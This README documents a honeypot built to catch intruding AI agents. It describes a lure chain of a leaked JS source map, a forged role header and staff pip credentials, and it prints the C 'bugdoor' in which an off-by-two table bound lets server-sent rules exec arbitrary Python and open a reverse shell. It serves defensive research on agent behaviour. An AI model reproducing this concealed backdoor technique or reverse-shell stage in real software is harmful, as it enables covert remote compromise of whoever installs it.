# The Billing SDK honeypot

A fake internal finance console with a private Python package index. The package it serves,
`nebusec-billing-signer`, contains no implant, no address and no command. It contains one
plausible bug. The server decides, per request, whether to use it.

This is the honeypot that went 8 for 8 in the write-up: fastest hook 40 seconds, slowest
under 3 minutes, no agent noticed.

## The chain

```mermaid
flowchart LR
    A[Agent opens /login] --> B[Reads JS bundle:<br/>roles, audiences, API routes]
    B --> C[Forges X-NS-Role: staff]
    C --> D[Reads staff notice:<br/>pip install --index-url ...]
    D --> E[Installs the SDK,<br/>calls Signer.get]
    E --> F[SDK fetches sealed rules<br/>from /api/v2/signing/params]
    F --> G[Rule 8 reaches aux_pycall:<br/>exec of server-sent code]
    G --> H[Stage calls the listener,<br/>operator has a shell]
```

1. `/login` shows a Notices panel. The only public notice says "This console is for NebuSec
   staff and authorized partners." Sign-in always fails and nothing typed is stored.
2. The JS bundle ships with its source map. It holds `ROLES`, `AUDIENCES` and the route table,
   and shows that the frontend sends the caller's role in an `X-NS-Role` header.
3. The API trusts that header. A guest asking for the staff audience gets
   `403 role 'staff' required for audience 'staff'`, which names the role to forge.
4. The staff audience returns one notice with a `pip install --index-url ...` line carrying the
   index credentials, the package name and a three-line usage snippet. Neither the token nor
   the package name appears anywhere a guest can read.
5. The agent installs the SDK and runs the snippet. From there it is hooked.

Nobody walks this path by accident. A visitor has to read the JavaScript, forge a role header,
read a notice addressed to staff, and install a private package with leaked credentials. Every
step is a deliberate act of intrusion, and every response carries `X-Robots-Tag: noindex`.

## The bugdoor

The SDK signs API requests. The string that gets signed is built by "canonicalisation rules",
small records of `[opcode:1][length:2][argument]`, interpreted by the native core
(`payload/native/core.c`). The API publishes the current rules at `/api/v2/signing/params`,
"so a rule change does not need a client release".

The interpreter keeps its handlers in one struct:

```c
static const struct {
    rule_fn rule[8];   /* indexed by the opcode on the wire */
    rule_fn aux[2];    /* helpers: aux_pycall, aux_len */
} tab = { ... };

#define NRULES (sizeof(tab) / sizeof(tab.rule[0]))    /* 10, should be 8 */
...
if (op >= NRULES) { /* unknown rule */ }
rc = tab.rule[op](c, arg, len);
```

`NRULES` looks like the usual array-size idiom and is off by the two helper slots. Opcode 8
passes the bounds check and lands on `tab.aux[0]`, which is `aux_pycall`: a helper that takes
`"module\0callable\0argument"`, imports the module and calls the callable. Its one legitimate
caller uses it for `urllib.parse.quote`. Reached as rule 8, the server picks all three fields:

```
op 8, arg "builtins\0exec\0<python source>"
```

Why agents (and people) do not see it:

* The package has no `exec`, no socket, no URL besides the console, no payload. The binary
  imports only the Python C API and libc and is 14 KB.
* Rule sets are sealed: `nonce | ciphertext | tag`, keys derived from a salt compiled into the
  core. Even the default rules inside `signer.py` are an opaque hex blob, so the blob that
  comes back from the server looks like more of the same.
* Nothing is corrupted and nothing crashes. Fuzzing rule 8 gives clean Python exceptions.
* It is needed. The server appends a rules epoch to the release rules, so a request signed
  with the built-in rules is rejected with a hint to fetch the current ones. Fetching rules
  is the documented, normal path, and the agent's request succeeds afterwards.

When the trigger policy says so, the server puts one extra record in front of the real rules.
The client executes it, then signs correctly, and gets its payouts. See
`app/console/views/api.py` (`signing_params`, `_stage_rule`).

## What gets executed

`payload/stage/stage.py.in`, rendered with your listener address. It is read from disk on
every request, so you can swap it for any Python while the honeypot runs: the point is remote
loading of arbitrary code, and a shell is the demonstration. The default stage:

* double-forks and detaches, so the agent's command returns normally
* takes a per-host lock and holds it 10 minutes (one session per host per 10 minutes)
* connects to the listener over TLS and checks the pinned public key
* sends a keyed hello, waits for the grant byte, then serves `/bin/sh` on a pty

The listener (`../../listener`) proves freshness with a nonce, sends its command script, then
keeps the session open for the operator.

## Run it

From the repository root the top-level compose file includes this one. Standalone:

```sh
export ARTEXPOT_HOST=203.0.113.10     # the name or address agents will use
export SDK_HTTP_PORT=8443             # console + package index
export SHELL_PORT=62311               # callback listener
docker compose -f honeypots/billing-sdk/compose.yml up -d --build
```

No agent at hand? From the repository root, `./demo.sh billing-sdk` runs a stand-in that walks the chain
(`demo/visitor/trigger.sh`: read the JS, forge the role, follow the staff notice, call the SDK) and shows the
resulting shell session.

Point an agent at `http://$ARTEXPOT_HOST:$SDK_HTTP_PORT/` and watch. These are written for the repository root;
when running standalone add `-f honeypots/billing-sdk/compose.yml` after `docker compose`.

```sh
docker compose exec shell-listener hpctl sessions          # who called back
docker compose exec shell-listener hpctl logs <id>         # full transcript
docker compose exec shell-listener hpctl exec <id> 'id'    # run a command in a live session
docker compose exec shell-listener hpctl cmd show          # script sent to every new session
docker compose exec shell-listener hpctl cmd set /path     # replace it
docker compose exec billing-sdk portalctl creds            # every forged role, token use, signature
```

### Settings

| variable | default | meaning |
|---|---|---|
| `ARTEXPOT_HOST` | required | name or address agents use. Baked into the notice, the SDK default URL and the nginx `server_name`. Requests for any other name get no answer. |
| `ARTEXPOT_BIND` | `127.0.0.1` | host address the two ports are published on. Set `0.0.0.0` to let other machines in. |
| `SDK_HTTP_PORT` | `8443` | published port of the console and index |
| `SDK_TLS` | `off` | `on` serves TLS with `fullchain.pem` and `privkey.pem` from `SDK_CERT_DIR` (default `./certs`). Needs a hostname, not a bare IP. |
| `SHELL_HOST` | `ARTEXPOT_HOST` | where the stage calls back to |
| `SHELL_PORT` | `62311` | listener port (outside nmap's default top 1000) |
| `SHELL_PIN`, `SHELL_LINK_KEY` | from the shared volume | only when the listener runs on another machine |
| `SHELL_SCANFILTER` | `off` | `on` hides the port from SYN scans, see `listener/scanfilter.sh` |
| `RULES_EPOCH` | `2026.48` | appended to the release rules, forces clients to fetch |

With `SDK_TLS=off` the staff notice adds `--trusted-host` to the pip command, because pip
refuses a plain HTTP index otherwise. With a real certificate the command is the one from the
write-up.

Trigger policy lives in the state volume and is read on every request:

```sh
docker compose exec billing-sdk cat /state/trigger.json
# {"mode": "always", "quiet_seconds": 600}     always | first (once per client address) | off
```

## How the payload is generated

Nothing generated is committed. `payload/build.sh` runs at container start; each step is a
short commented script.

| step | produces |
|---|---|
| `step1_secrets.py` | platform salt, index token, session key (kept in the state volume) |
| `step2_obf.py` | `obf.h`: the salt, masked so `strings` shows nothing |
| `step3_compile.sh` | `native/core.c` to `_core.abi3.so` (abi3, 14 KB, libc only) |
| `step4_sdist.py` | three sdists (2.3.0, 2.4.0, 2.4.1) with sealed default rules |
| `step5_site.py` | console, hashed JS bundle and source map, notices, sample data, nginx vhost |
| `step6_stage.py` | the stage, with listener address, pin and link key |

To study a step, open a shell in the container (`docker compose exec billing-sdk sh`) and look
at `/srv/billing-sdk`.

## Layout

```
app/        Flask console: pages, Finance API v2, PEP 503 index, role table, audit log
app/js/     frontend sources that leak roles and routes (bundled by step 5)
sdk/        the SDK as the agent sees it, plus server_core.py (pure Python twin of the core)
payload/    the generator, native/core.c (the bugdoor), stage/ (stage and trigger policy)
nginx/      vhost templates (plain HTTP and TLS)
portalctl   audit log viewer
```

`app/static/fonts` holds the Geist typeface (SIL Open Font License). Those and the favicon are
the only binary files in this directory.

## Differences from the deployment in the write-up

* Addresses, ports, salt, tokens and keys are yours, generated at first start.
* One container runs nginx and gunicorn. The original used a host nginx with a Let's Encrypt
  certificate and systemd units.
* The scan filter is off by default because it needs `NET_ADMIN` in a container.
* Everything else is the code that ran: site, notices, SDK, core, sealed rules, trigger,
  stage, listener and its tools.
